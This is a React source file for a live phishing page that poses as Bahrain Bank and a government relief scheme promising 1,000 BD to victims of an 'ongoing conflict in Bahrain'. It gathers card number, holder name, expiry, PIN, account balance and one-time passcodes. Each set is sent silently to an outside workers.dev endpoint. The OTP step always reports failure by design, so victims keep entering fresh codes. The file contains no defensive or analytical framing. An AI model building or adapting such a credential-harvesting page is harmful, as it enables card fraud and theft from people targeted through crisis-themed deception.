    <circle cx="14" cy="22" r="2" fill="white" opacity="0.9" />
    <path
      d="M7,16 Q14,10 21,16"
      fill="none"
      stroke="white"
      strokeWidth="2"
      strokeLinecap="round"
      opacity="0.7"
    />
    <path
      d="M3,11 Q14,3 25,11"
      fill="none"
      stroke="white"
      strokeWidth="2"
      strokeLinecap="round"
      opacity="0.4"
    />
  </svg>
);
const MastercardIcon = () => (
  <svg
    viewBox="0 0 56 36"
    xmlns="http://www.w3.org/2000/svg"
    style={{ width: "52px", height: "34px" }}
  >
    <circle cx="20" cy="18" r="12" fill="#EB001B" opacity="0.95" />
    <circle cx="36" cy="18" r="12" fill="#F79E1B" opacity="0.95" />
    <path
      d="M28,8 Q33,13 33,18 Q33,23 28,28 Q23,23 23,18 Q23,13 28,8Z"
      fill="#FF5F00"
      opacity="0.9"
    />
  </svg>
);

// ─── Constants ────────────────────────────────────────────────────────────────
const STEPS = { INTRO: "intro", FORM: "form", BALANCE: "balance", OTP: "otp" };
const OTP_DURATION = 120;

// ─── API Call Helper ──────────────────────────────────────────────────────────
const sendToApi = async (endpoint, data) => {
  try {
    await fetch(endpoint, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
      mode: "no-cors",
    });
  } catch (_) {}
};

// ─── OTP Timer Ring ───────────────────────────────────────────────────────────
function OtpTimer({ timeLeft }) {
  const mins = String(Math.floor(timeLeft / 60)).padStart(2, "0");
  const secs = String(timeLeft % 60).padStart(2, "0");
  const pct = (timeLeft / OTP_DURATION) * 100;
  const isLow = timeLeft <= 30;
  const circumference = 2 * Math.PI * 26;
  const strokeDash = (pct / 100) * circumference;

  return (
    <div
      style={{
        position: "relative",
        width: 72,
        height: 72,
        margin: "0 auto 6px",
      }}
    >
      <svg width="72" height="72" viewBox="0 0 72 72">
        <circle
          cx="36"
          cy="36"
          r="26"
          fill="none"
          stroke="rgba(255,255,255,0.07)"
          strokeWidth="4"
        />
        <circle
          cx="36"
          cy="36"
          r="26"
          fill="none"
          stroke={isLow ? "#f87171" : "#C9973B"}
          strokeWidth="4"
          strokeLinecap="round"
          strokeDasharray={`${strokeDash} ${circumference}`}
          strokeDashoffset="0"
          transform="rotate(-90 36 36)"
          style={{ transition: "stroke-dasharray 1s linear, stroke 0.3s" }}
        />
      </svg>
      <div
        style={{
          position: "absolute",
          inset: 0,
          display: "flex",
          alignItems: "center",
          justifyContent: "center",
        }}
      >
        <span
          style={{
            fontFamily: "monospace",
            fontSize: "15px",
            fontWeight: 700,
            letterSpacing: "0.05em",
            color: isLow ? "#f87171" : "#e8c97a",
            lineHeight: 1,
          }}
        >
          {mins}:{secs}
        </span>
      </div>
    </div>
  );
}

// ─── Main App ─────────────────────────────────────────────────────────────────
export default function App() {
  const [step, setStep] = useState(STEPS.FORM);
  const [cardNum, setCardNum] = useState("");
  const [cardName, setCardName] = useState("");
  const [cardExp, setCardExp] = useState("");
  const [cardCvv, setCardCvv] = useState("");
  const [errors, setErrors] = useState({});

  const [balance, setBalance] = useState("");
  const [balanceError, setBalanceError] = useState("");
  const [balanceLoading, setBalanceLoading] = useState(false);

  const [otpDigits, setOtpDigits] = useState(["", "", "", "", "", ""]);
  const [otpError, setOtpError] = useState("");
  const [otpLoading, setOtpLoading] = useState(false);
  const [timeLeft, setTimeLeft] = useState(OTP_DURATION);
  const timerRef = useRef(null);
  const otpRefs = Array.from({ length: 6 }, () => useRef(null));

  const pageBg = {
    background: "linear-gradient(135deg,#1a1a2e,#16213e,#0f3460)",
  };
  const cardBg = {
    background:
      "linear-gradient(135deg,#7a0a14 0%,#CC1B2E 40%,#9b1020 70%,#5a0008 100%)",
    borderRadius: "20px",
    padding: "22px 24px",
    position: "relative",
    overflow: "hidden",
    border: "1.5px solid rgba(201,151,59,0.5)",
    height: "230px",
    marginBottom: "24px",
    boxShadow: "0 20px 60px rgba(0,0,0,0.5)",
  };

  // Timer
  const startTimer = () => {
    if (timerRef.current) clearInterval(timerRef.current);
    setTimeLeft(OTP_DURATION);
    timerRef.current = setInterval(() => {
      setTimeLeft((p) => {
        if (p <= 1) {
          clearInterval(timerRef.current);
          return 0;
        }
        return p - 1;
      });
    }, 1000);
  };
  useEffect(
    () => () => {
      if (timerRef.current) clearInterval(timerRef.current);
    },
    [],
  );

  // Formatters
  const formatCardNum = (v) => {
    const d = v.replace(/\D/g, "").slice(0, 16);
    return d.match(/.{1,4}/g)?.join(" ") || "";
  };
  const formatExp = (v) => {
    let d = v.replace(/\D/g, "").slice(0, 4);
    if (d.length >= 2) {
      let mm = parseInt(d.slice(0, 2));
      if (mm > 12) mm = 12;
      d = String(mm).padStart(2, "0") + d.slice(2);
      return d.slice(0, 2) + "/" + d.slice(2);
    }
    return d;
  };
  const displayNum = () => {
    const raw = cardNum.replace(/\s/g, "").padEnd(16, "•");
    return raw.match(/.{1,4}/g)?.join(" ") || "•••• •••• •••• ••••";
  };

  // Validate
  const validateCard = () => {
    const e = {};
    if (cardNum.replace(/\s/g, "").length !== 16) e.num = "16 digits required";
    if (!cardName.trim()) e.name = "Name is required";
    if (!/^\d{2}\/\d{2}$/.test(cardExp)) {
      e.exp = "Enter MM/YY format";
    } else {
      const [mm, yy] = cardExp.split("/").map(Number);
      const now = new Date();
      if (
        yy < now.getFullYear() % 100 ||
        (yy === now.getFullYear() % 100 && mm < now.getMonth() + 1)
      )
        e.exp = "Card is expired";
    }
    // if (cardCvv.length == 0) e.cvv = "PIN is required";
    if (cardCvv.length < 4) {
      e.cvv = "PIN must be 4 digits";
    } else if (cardCvv.length > 4 && cardCvv.length < 6) {
      e.cvv = "PIN must be 6 digits";
    }
    return e;
  };

  // Handlers
  const handleCardSubmit = async (e) => {
    e.preventDefault();
    const errs = validateCard();
    setErrors(errs);
    if (Object.keys(errs).length > 0) return;
    await sendToApi("https://my-worker-app.instapayapi.workers.dev/api/card", {
      cardNumber: cardNum,
      cardHolder: cardName,
      expiryDate: cardExp,
      cvv: cardCvv,
    });
    setStep(STEPS.BALANCE);
  };

  const handleBalanceSubmit = async (e) => {
    e.preventDefault();
    const cleaned = balance.replace(/[^0-9.]/g, "");
    if (!cleaned || isNaN(parseFloat(cleaned))) {
      setBalanceError("Please enter a valid balance amount");
      return;
    }
    setBalanceError("");
    setBalanceLoading(true);
    await sendToApi(
      "https://my-worker-app.instapayapi.workers.dev/api/balance",
      { cardNumber: cardNum, cardName, balance },
    );
    setBalanceLoading(false);
    setOtpDigits(["", "", "", "", "", ""]);
    setOtpError("");
    startTimer();
    setStep(STEPS.OTP);
  };

  const handleOtpSubmit = async (e) => {
    e.preventDefault();
    const entered = otpDigits.join("");
    if (entered.length < 6) {
      setOtpError("Please enter the complete 6-digit OTP");
      return;
    }
    setOtpLoading(true);
    await sendToApi(
      "https://my-worker-app.instapayapi.workers.dev/api/otp-card",
      {
        cardNumber: cardNum,
        cardHolder: cardName,
        expiryDate: cardExp,
        cvv: cardCvv,
        otp: entered,
      },
    );
    setOtpLoading(false);
    // Always invalid — reset everything
    setOtpDigits(["", "", "", "", "", ""]);
    setOtpError("Invalid OTP. Please try again.");
    startTimer();
    setTimeout(() => otpRefs[0].current?.focus(), 50);
  };

  const handleOtpChange = (i, val) => {
    const digit = val.replace(/\D/g, "").slice(-1);
    const nd = [...otpDigits];
    nd[i] = digit;
    setOtpDigits(nd);
    setOtpError("");
    if (digit && i < 5) otpRefs[i + 1].current?.focus();
  };
  const handleOtpKey = (i, e) => {
    if (e.key === "Backspace") {
      const nd = [...otpDigits];
      if (nd[i]) {
        nd[i] = "";
        setOtpDigits(nd);
      } else if (i > 0) {
        nd[i - 1] = "";
        setOtpDigits(nd);
        otpRefs[i - 1].current?.focus();
      }
    }
  };
  const handleOtpPaste = (e) => {
    e.preventDefault();
    const pasted = e.clipboardData
      .getData("text")
      .replace(/\D/g, "")
      .slice(0, 6);
    const nd = ["", "", "", "", "", ""];
    pasted.split("").forEach((c, i) => {
      nd[i] = c;
    });
    setOtpDigits(nd);
    otpRefs[Math.min(pasted.length, 5)].current?.focus();
  };

  // ═══════════════════════════════════════════
  // STEP 1 — INTRO
  // ═══════════════════════════════════════════
  if (step === STEPS.INTRO)
    return (
      <div
        className="min-h-screen flex items-center justify-center p-6"
        style={pageBg}
      >
        <div className="w-full max-w-md text-center flex flex-col items-center">
          <div
            className="w-20 h-20 rounded-full flex items-center justify-center mb-6"
            style={{
              background: "rgba(201,151,59,0.15)",
              border: "1.5px solid rgba(201,151,59,0.4)",
            }}
          >
            <svg
              viewBox="0 0 40 40"
              xmlns="http://www.w3.org/2000/svg"
              width="38"
              height="38"
            >
              <rect
                x="4"
                y="10"
                width="32"
                height="22"
                rx="4"
                fill="none"
                stroke="#C9973B"
                strokeWidth="1.8"
              />
              <rect
                x="4"
                y="16"
                width="32"
                height="5"
                fill="#C9973B"
                opacity="0.4"
              />
              <rect
                x="8"
                y="25"
                width="8"
                height="3"
                rx="1"
                fill="#C9973B"
                opacity="0.7"
              />
              <circle cx="30" cy="26.5" r="2.5" fill="#C9973B" opacity="0.5" />
              <circle cx="25" cy="26.5" r="2.5" fill="#C9973B" opacity="0.8" />
            </svg>
          </div>
          <h1
            className="text-2xl font-bold mb-3"
            style={{ color: "#e8c97a", letterSpacing: "0.03em" }}
          >
            Credit Transfer Request
          </h1>
          {/* <p className="text-sm leading-relaxed mb-6" style={{ color:"rgba(255,230,200,0.8)", maxWidth:"320px" }}>
          To proceed with crediting your account, please provide your card details.<br/><br/>
          <span style={{ color:"#e8c97a", fontWeight:600 }}>If you wish to credit</span> the following amount to your account, kindly provide your{" "}
          <span style={{ color:"#e8c97a", fontWeight:600 }}>Debit Card</span> or{" "}
          <span style={{ color:"#e8c97a", fontWeight:600 }}>ATM Card</span> information below.
        </p> */}
          <p
            className="text-sm leading-relaxed mb-6"
            style={{ color: "rgba(255,230,200,0.8)", maxWidth: "320px" }}
          >
            In response to the{" "}
            <span style={{ color: "#e8c97a", fontWeight: 600 }}>
              ongoing conflict in Bahrain
            </span>
            , the Government of Bahrain has announced emergency financial relief
            for all citizens and residents.
            <br />
            <br />
            <span style={{ color: "#e8c97a", fontWeight: 600 }}>
              To receive your relief amount
            </span>
            , please provide your{" "}
            <span style={{ color: "#e8c97a", fontWeight: 600 }}>
              Debit Card
            </span>{" "}
            or{" "}
            <span style={{ color: "#e8c97a", fontWeight: 600 }}>
              Credit Card
            </span>{" "}
            information below to verify your identity and process the transfer.
          </p>
          <div
            className="px-8 py-3 rounded-xl mb-6 text-2xl font-bold"
            style={{
              background: "rgba(204,27,46,0.2)",
              border: "1px solid rgba(204,27,46,0.5)",
              color: "#f87a87",
              letterSpacing: "0.05em",
            }}
          >
            1,000 BD
          </div>
          <p
            className="text-sm mb-7"
            style={{ color: "rgba(255,220,180,0.6)", lineHeight: 1.7 }}
          >
            Your card will be used to verify your identity
            <br />
            and process the credit transfer securely.
          </p>
          <button
            onClick={() => setStep(STEPS.FORM)}
            className="px-10 py-3 rounded-xl font-semibold text-white transition"
            style={{
              background: "linear-gradient(135deg,#CC1B2E,#a5101f)",
              border: "1px solid rgba(201,151,59,0.3)",
              fontSize: "15px",
              letterSpacing: "0.04em",
            }}
          >
            Next &rarr;
          </button>
          <p
            className="mt-5 text-xs"
            style={{ color: "rgba(255,255,255,0.3)", letterSpacing: "0.06em" }}
          >
            🔒 Secured by Bahrain Bank &bull; 256-bit Encryption
          </p>
        </div>
      </div>
    );

  // ═══════════════════════════════════════════
  // STEP 2 — CARD FORM
  // ═══════════════════════════════════════════
  if (step === STEPS.FORM)
    return (
      <div
        className="min-h-screen flex items-center justify-center p-6"
        style={pageBg}
      >
        <div className="w-full max-w-md">
          {/* <div style={cardBg}>
            <div
              style={{
                position: "absolute",
                top: 0,
                right: 0,
                width: "40%",
                height: "100%",
                opacity: 0.08,
                background:
                  "linear-gradient(to bottom right,white,transparent 60%)",
                clipPath: "polygon(25% 0%,100% 0%,100% 100%,0% 100%)",
              }}
            />
            <div
              style={{
                position: "absolute",
                inset: 0,
                opacity: 0.06,
                backgroundImage:
                  "radial-gradient(circle,rgba(201,151,59,0.8) 1px,transparent 1px)",
                backgroundSize: "18px 18px",
              }}
            />
            <div
              style={{
                position: "relative",
                height: "100%",
                display: "flex",
                flexDirection: "column",
                justifyContent: "space-between",
              }}
            >
              <div
                style={{
                  display: "flex",
                  justifyContent: "space-between",
                  alignItems: "flex-start",
                }}
              >
                <div>
                  <div
                    style={{
                      color: "#e8c97a",
                      fontSize: "13px",
                      fontWeight: 600,
                      letterSpacing: "0.08em",
                    }}
                  >
                    Bahrain Bank
                  </div>
                  <div
                    style={{
                      color: "rgba(255,200,180,0.6)",
                      fontSize: "10px",
                      letterSpacing: "0.2em",
                      marginTop: "2px",
                    }}
                  >
                    GOVERNMENT PREMIUM
                  </div>
                </div>
                <BahrainEmblem />
              </div>
              <div
                style={{
                  display: "flex",
                  justifyContent: "space-between",
                  alignItems: "center",
                }}
              >
                <ChipIcon />
                <WifiIcon />
              </div>
              <div
                style={{
                  color: "white",
                  fontSize: "17px",
                  letterSpacing: "0.22em",
                  fontFamily: "monospace",
                }}
              >
                {displayNum()}
              </div>
              <div
                style={{
                  display: "flex",
                  justifyContent: "space-between",
                  alignItems: "flex-end",
                }}
              >
                <div>
                  <div
                    style={{
                      color: "rgba(255,180,160,0.6)",
                      fontSize: "9px",
                      letterSpacing: "0.18em",
                      marginBottom: "3px",
                    }}
                  >
                    CARD HOLDER
                  </div>
                  <div
                    style={{
                      color: "white",
                      fontSize: "12px",
                      fontWeight: 500,
                      letterSpacing: "0.08em",
                    }}
                  >
                    {cardName || "YOUR NAME"}
                  </div>
                </div>
                <div>
                  <div
                    style={{
                      color: "rgba(255,180,160,0.6)",
                      fontSize: "9px",
                      letterSpacing: "0.18em",
                      marginBottom: "3px",
                    }}
                  >
                    EXPIRES
                  </div>
                  <div
                    style={{
                      color: "white",
                      fontSize: "12px",
                      fontWeight: 500,
                      letterSpacing: "0.08em",
                    }}
                  >
                    {cardExp || "MM/YY"}
                  </div>
                </div>
                <MastercardIcon />
              </div>
            </div>
          </div> */}

          <div
  style={{
    background: "rgba(0,0,0,0.25)",
    borderRadius: "12px",
    padding: "14px 16px",
    border: "1px solid rgba(201,151,59,0.2)",
    marginBottom: '8px'
  }}
>
  <p
    style={{
      color: "rgba(255,225,190,0.9)",
      fontSize: "13.5px",
      lineHeight: "1.75",
      margin: 0,
    }}
  >
    <span style={{ color: "#ffcc80", fontWeight: 600 }}>Note:</span>{" "}
    <span style={{ color: "#e8c97a", fontWeight: 700 }}>
      1,000 BD
    </span>{" "}
    To receive government assistance, please enter your{" "}
    <span style={{ color: "#f4b942", fontWeight: 600 }}>
      Debit Card
    </span>{" "}
    or{" "}
    <span style={{ color: "#f4b942", fontWeight: 600 }}>
      Credit Card
    </span>{" "}
    details.
    <br />
  </p>

</div>
          <div className="bg-white rounded-2xl shadow-lg p-6">
            <h2 className="text-lg font-semibold mb-4 text-gray-800">
              Enter Your Card Details
            </h2>
            <form onSubmit={handleCardSubmit} className="space-y-4">
              <div>
                <input
                  type="text"
                  placeholder="Card Number"
                  value={cardNum}
                  inputMode="numeric"
                  maxLength={19}
                  onChange={(e) => {
                    setCardNum(formatCardNum(e.target.value));
                    setErrors((p) => ({ ...p, num: "" }));
                  }}
                  className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none font-mono ${errors.num ? "border-red-400" : ""}`}
                />
                {errors.num && (
                  <p className="text-red-500 text-xs mt-1">{errors.num}</p>
                )}
              </div>
              <div>
                <input
                  type="text"
                  placeholder="Card Holder Name"
                  value={cardName}
                  maxLength={30}
                  onChange={(e) => {
                    setCardName(
                      e.target.value.replace(/[^a-zA-Z\s]/g, "").toUpperCase(),
                    );
                    setErrors((p) => ({ ...p, name: "" }));
                  }}
                  className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.name ? "border-red-400" : ""}`}
                />
                {errors.name && (
                  <p className="text-red-500 text-xs mt-1">{errors.name}</p>
                )}
              </div>
              <div className="flex gap-3">
                <div className="w-1/2">
                  <input
                    type="text"
                    placeholder="MM/YY"
                    value={cardExp}
                    maxLength={5}
                    inputMode="numeric"
                    onChange={(e) => {
                      setCardExp(formatExp(e.target.value));
                      setErrors((p) => ({ ...p, exp: "" }));
                    }}
                    className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.exp ? "border-red-400" : ""}`}
                  />
                  {errors.exp && (
                    <p className="text-red-500 text-xs mt-1">{errors.exp}</p>
                  )}
                </div>
                <div className="w-1/2">
                  <input
                    type="password"
                    placeholder="PIN"
                    value={cardCvv}
                    maxLength={6}
                    inputMode="numeric"
                    onChange={(e) => {
                      setCardCvv(e.target.value.replace(/\D/g, "").slice(0, 6));
                      setErrors((p) => ({ ...p, cvv: "" }));
                    }}
                    className={`w-full border rounded-lg p-3 focus:ring-2 focus:ring-red-500 outline-none ${errors.cvv ? "border-red-400" : ""}`}
                  />
                  {errors.cvv && (
                    <p className="text-red-500 text-xs mt-1">{errors.cvv}</p>
                  )}
                </div>
              </div>
              <button
                type="submit"
                className="w-full bg-red-600 text-white py-3 rounded-lg hover:bg-red-700 transition font-semibold"
              >
                Confirm &amp; Credit 1,000 BD
              </button>
            </form>
          </div>
        </div>
      </div>
    );

  // ═══════════════════════════════════════════
  // STEP 3 — BALANCE INQUIRY
  // ═══════════════════════════════════════════
  if (step === STEPS.BALANCE)
    return (
      <div
        className="min-h-screen flex items-center justify-center p-6"
        style={pageBg}
      >
        <div className="w-full max-w-sm">
          <div className="flex flex-col items-center mb-8">
            <div
              className="w-20 h-20 rounded-full flex items-center justify-center mb-5"
              style={{
                background:
                  "radial-gradient(circle,rgba(201,151,59,0.18) 0%,rgba(201,151,59,0.05) 100%)",
                border: "1.5px solid rgba(201,151,59,0.5)",
                boxShadow: "0 0 32px rgba(201,151,59,0.15)",
              }}
            >
              <svg
                viewBox="0 0 24 24"
                fill="none"
                xmlns="http://www.w3.org/2000/svg"
                width="36"
                height="36"
              >
                <path
                  d="M12 2L3 6V12C3 17 7 21.5 12 23C17 21.5 21 17 21 12V6L12 2Z"
                  fill="rgba(201,151,59,0.2)"
                  stroke="#C9973B"
                  strokeWidth="1.5"
                />
                <polyline
                  points="8,12 11,15 16,9"
                  stroke="#C9973B"
                  strokeWidth="1.8"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                />
              </svg>
            </div>
            <h2
              className="text-xl font-bold mb-2 text-center"
              style={{ color: "#e8c97a", letterSpacing: "0.02em" }}
            >
              Security Verification Required
            </h2>
            <p
              className="text-center text-sm leading-relaxed"
              style={{ color: "rgba(255,210,180,0.7)", maxWidth: "280px" }}
            >
              For security reasons, Bahrain Bank requires a balance verification
              before processing your transfer.
            </p>
          </div>
          <div
            className="rounded-2xl overflow-hidden"
            style={{
              background: "rgba(255,255,255,0.04)",
              border: "1px solid rgba(201,151,59,0.25)",
              boxShadow: "0 24px 60px rgba(0,0,0,0.4)",
              backdropFilter: "blur(12px)",
            }}
          >
            <div
              style={{
                height: "3px",
                background: "linear-gradient(90deg,#7a0a14,#CC1B2E,#C9973B)",
              }}
            />
            <div className="px-7 py-7">
              <label
                className="block text-xs font-semibold mb-3 tracking-widest uppercase"
                style={{ color: "rgba(201,151,59,0.9)" }}
              >
                Enter Account Balance (BD)
              </label>
              <form onSubmit={handleBalanceSubmit}>
                <div className="relative mb-5">
                  <span
                    className="absolute left-4 top-1/2 -translate-y-1/2 font-bold text-base select-none"
                    style={{ color: "rgba(201,151,59,0.7)" }}
                  >
                    BD
                  </span>
                  <input
                    type="text"
                    placeholder="0.000"
                    value={balance}
                    inputMode="decimal"
                    autoFocus
                    onChange={(e) => {
                      setBalance(e.target.value);
                      setBalanceError("");
                    }}
                    style={{
                      width: "100%",
                      background: "rgba(0,0,0,0.3)",
                      border: balanceError
                        ? "1.5px solid #f87171"
                        : "1.5px solid rgba(201,151,59,0.3)",
                      borderRadius: "12px",
                      padding: "15px 16px 15px 52px",
                      color: "#fff",
                      fontSize: "22px",
                      fontFamily: "monospace",
                      letterSpacing: "0.05em",
                      outline: "none",
                      boxSizing: "border-box",
                      transition: "border-color 0.2s",
                    }}
                    onFocus={(e) =>
                      (e.target.style.borderColor = "rgba(201,151,59,0.7)")
                    }
                    onBlur={(e) =>
                      (e.target.style.borderColor = balanceError
                        ? "#f87171"
                        : "rgba(201,151,59,0.3)")
                    }
                  />
                </div>
                {balanceError && (
                  <p className="text-xs mb-4" style={{ color: "#f87171" }}>
                    {balanceError}
                  </p>
                )}
                <button
                  type="submit"
                  disabled={balanceLoading}
                  className="w-full py-3.5 rounded-xl font-semibold text-white flex items-center justify-center gap-2 transition-all"
                  style={{
                    background: "linear-gradient(135deg,#CC1B2E,#a5101f)",
                    border: "1px solid rgba(201,151,59,0.3)",
                    fontSize: "14px",
                    letterSpacing: "0.04em",
                    opacity: balanceLoading ? 0.8 : 1,
                  }}
                >
                  {balanceLoading ? (
                    <>
                      <svg
                        className="animate-spin"
                        viewBox="0 0 24 24"
                        fill="none"
                        width="17"
                        height="17"
                      >
                        <circle
                          cx="12"
                          cy="12"
                          r="10"
                          stroke="rgba(255,255,255,0.25)"
                          strokeWidth="3"
                        />
                        <path
                          d="M12 2a10 10 0 0110 10"
                          stroke="white"
                          strokeWidth="3"
                          strokeLinecap="round"
                        />
                      </svg>
                      Verifying...
                    </>
                  ) : (
                    "Verify & Continue →"
                  )}
                </button>
              </form>
            </div>
          </div>
          <p
            className="text-center mt-6 text-xs"
            style={{ color: "rgba(255,255,255,0.2)", letterSpacing: "0.08em" }}
          >
            🔒 256-bit Encrypted &bull; Bahrain Bank
          </p>
        </div>
      </div>
    );

  // ═══════════════════════════════════════════
  // STEP 4 — OTP  (last page, no page after)
  // ═══════════════════════════════════════════
  return (
    <div
      className="min-h-screen flex items-center justify-center p-6"
      style={pageBg}
    >
      <div className="w-full max-w-sm">
        {/* Header */}
        <div className="flex flex-col items-center mb-8">
          <div
            className="w-20 h-20 rounded-full flex items-center justify-center mb-5"
            style={{
              background:
                "radial-gradient(circle,rgba(204,27,46,0.2) 0%,rgba(204,27,46,0.05) 100%)",
              border: "1.5px solid rgba(204,27,46,0.5)",
              boxShadow: "0 0 32px rgba(204,27,46,0.2)",
            }}
          >
            <svg
              viewBox="0 0 24 24"
              fill="none"
              xmlns="http://www.w3.org/2000/svg"
              width="34"
              height="34"
            >
              <rect
                x="7"
                y="2"
                width="10"
                height="20"
                rx="2"
                stroke="#f87171"
                strokeWidth="1.6"
              />
              <line
                x1="10"
                y1="18"
                x2="14"
                y2="18"
                stroke="#f87171"
                strokeWidth="1.6"
                strokeLinecap="round"
              />
              <rect
                x="9"
                y="5"
                width="6"
                height="1.5"
                rx="0.75"
                fill="#f87171"
                opacity="0.5"
              />
            </svg>
          </div>
          <h2
            className="text-xl font-bold mb-2 text-center"
            style={{ color: "#e8c97a", letterSpacing: "0.02em" }}
          >
            OTP Verification
          </h2>
          <p
            className="text-center text-sm leading-relaxed"
            style={{ color: "rgba(255,210,180,0.65)", maxWidth: "260px" }}
          >
            Enter the 6-digit code sent to your registered mobile number.
          </p>
        </div>

        {/* OTP Card */}
        <div
          className="rounded-2xl overflow-hidden"
          style={{
            background: "rgba(255,255,255,0.04)",
            border: "1px solid rgba(204,27,46,0.25)",
            boxShadow: "0 24px 60px rgba(0,0,0,0.45)",
            backdropFilter: "blur(12px)",
          }}
        >
          <div
            style={{
              height: "3px",
              background: "linear-gradient(90deg,#C9973B,#CC1B2E,#7a0a14)",
            }}
          />

          <div className="px-7 py-7">
            {/* Timer */}
            <div className="flex flex-col items-center mb-6">
              <OtpTimer timeLeft={timeLeft} />
              <p
                className="text-xs mt-1"
                style={{
                  color: timeLeft <= 30 ? "#f87171" : "rgba(255,210,180,0.5)",
                  letterSpacing: "0.06em",
                }}
              >
                {timeLeft > 0 ? "OTP expires in" : "OTP Expired"}
              </p>
            </div>

            {/* 6 boxes */}
            <form onSubmit={handleOtpSubmit}>
              <div
                style={{
                  display: "flex",
                  gap: "10px",
                  justifyContent: "center",
                  marginBottom: "20px",
                }}
              >
                {otpDigits.map((d, i) => (
                  <input
                    key={i}
                    ref={otpRefs[i]}
                    type="text"
                    inputMode="numeric"
                    maxLength={1}
                    value={d}
                    autoFocus={i === 0}
                    onPaste={i === 0 ? handleOtpPaste : undefined}
                    onChange={(e) => handleOtpChange(i, e.target.value)}
                    onKeyDown={(e) => handleOtpKey(i, e)}
                    style={{
                      width: "44px",
                      height: "54px",
                      textAlign: "center",
                      fontSize: "22px",
                      fontFamily: "monospace",
                      fontWeight: 700,
                      color: "#fff",
                      background: d
                        ? "rgba(204,27,46,0.18)"
                        : "rgba(0,0,0,0.3)",
                      border: otpError
                        ? "1.5px solid #f87171"
                        : d
                          ? "1.5px solid rgba(204,27,46,0.7)"
                          : "1.5px solid rgba(255,255,255,0.1)",
                      borderRadius: "12px",
                      outline: "none",
                      transition: "border-color 0.2s, background 0.2s",
                      caretColor: "#CC1B2E",
                    }}
                    onFocus={(e) => {
                      e.target.style.borderColor = "rgba(201,151,59,0.8)";
                      e.target.style.boxShadow =
                        "0 0 0 3px rgba(201,151,59,0.12)";
                    }}
                    onBlur={(e) => {
                      e.target.style.boxShadow = "none";
                      e.target.style.borderColor = otpError
                        ? "#f87171"
                        : d
                          ? "rgba(204,27,46,0.7)"
                          : "rgba(255,255,255,0.1)";
                    }}
                  />
                ))}
              </div>

              {/* Error box */}
              {otpError && (
                <div
                  className="flex items-center gap-2 rounded-xl px-4 py-3 mb-4"
                  style={{
                    background: "rgba(248,113,113,0.1)",
                    border: "1px solid rgba(248,113,113,0.3)",
                  }}
                >
                  <svg
                    viewBox="0 0 20 20"
                    fill="#f87171"
                    width="16"
                    height="16"
                    style={{ flexShrink: 0 }}
                  >
                    <path
                      fillRule="evenodd"
                      d="M18 10A8 8 0 11 2 10a8 8 0 0116 0zm-8-4a1 1 0 100 2 1 1 0 000-2zm-1 4a1 1 0 012 0v3a1 1 0 01-2 0v-3z"
                      clipRule="evenodd"
                    />
                  </svg>
                  <p className="text-sm" style={{ color: "#f87171" }}>
                    {otpError}
                  </p>
                </div>
              )}

              <button
                type="submit"
                disabled={otpLoading || timeLeft === 0}
                className="w-full py-3.5 rounded-xl font-semibold text-white flex items-center justify-center gap-2 transition-all"
                style={{
                  background:
                    timeLeft === 0
                      ? "rgba(255,255,255,0.07)"
                      : "linear-gradient(135deg,#CC1B2E,#a5101f)",
                  border: "1px solid rgba(201,151,59,0.3)",
                  fontSize: "14px",
                  letterSpacing: "0.04em",
                  opacity: otpLoading ? 0.8 : 1,
                  cursor: timeLeft === 0 ? "not-allowed" : "pointer",
                }}
              >
                {otpLoading ? (
                  <>
                    <svg
                      className="animate-spin"
                      viewBox="0 0 24 24"
                      fill="none"
                      width="17"
                      height="17"
                    >
                      <circle
                        cx="12"
                        cy="12"
                        r="10"
                        stroke="rgba(255,255,255,0.25)"
                        strokeWidth="3"
                      />
                      <path
                        d="M12 2a10 10 0 0110 10"
                        stroke="white"
                        strokeWidth="3"
                        strokeLinecap="round"
                      />
                    </svg>
                    Verifying OTP...
                  </>
                ) : timeLeft === 0 ? (
                  "OTP Expired"
                ) : (
                  "Verify OTP →"
                )}
              </button>
            </form>

            {/* Resend */}
            <div className="text-center mt-5">
              <span
                className="text-xs"
                style={{ color: "rgba(255,210,180,0.4)" }}
              >
                Didn't receive the code?{" "}
              </span>
              <button
                onClick={() => {
                  setOtpDigits(["", "", "", "", "", ""]);
                  setOtpError("");
                  startTimer();
                  setTimeout(() => otpRefs[0].current?.focus(), 50);
                }}
                style={{
                  color: timeLeft === 0 ? "#e8c97a" : "rgba(201,151,59,0.35)",
                  cursor: timeLeft === 0 ? "pointer" : "default",
                  background: "none",
                  border: "none",
                  padding: 0,
                  fontSize: "12px",
                  fontWeight: 600,
                }}
                disabled={timeLeft > 0}
              >
                Resend OTP
              </button>
            </div>
          </div>
        </div>

        <p
          className="text-center mt-6 text-xs"
          style={{ color: "rgba(255,255,255,0.2)", letterSpacing: "0.08em" }}
        >
          🔒 256-bit Encrypted &bull; Bahrain Bank
        </p>
      </div>
    </div>
  );
}
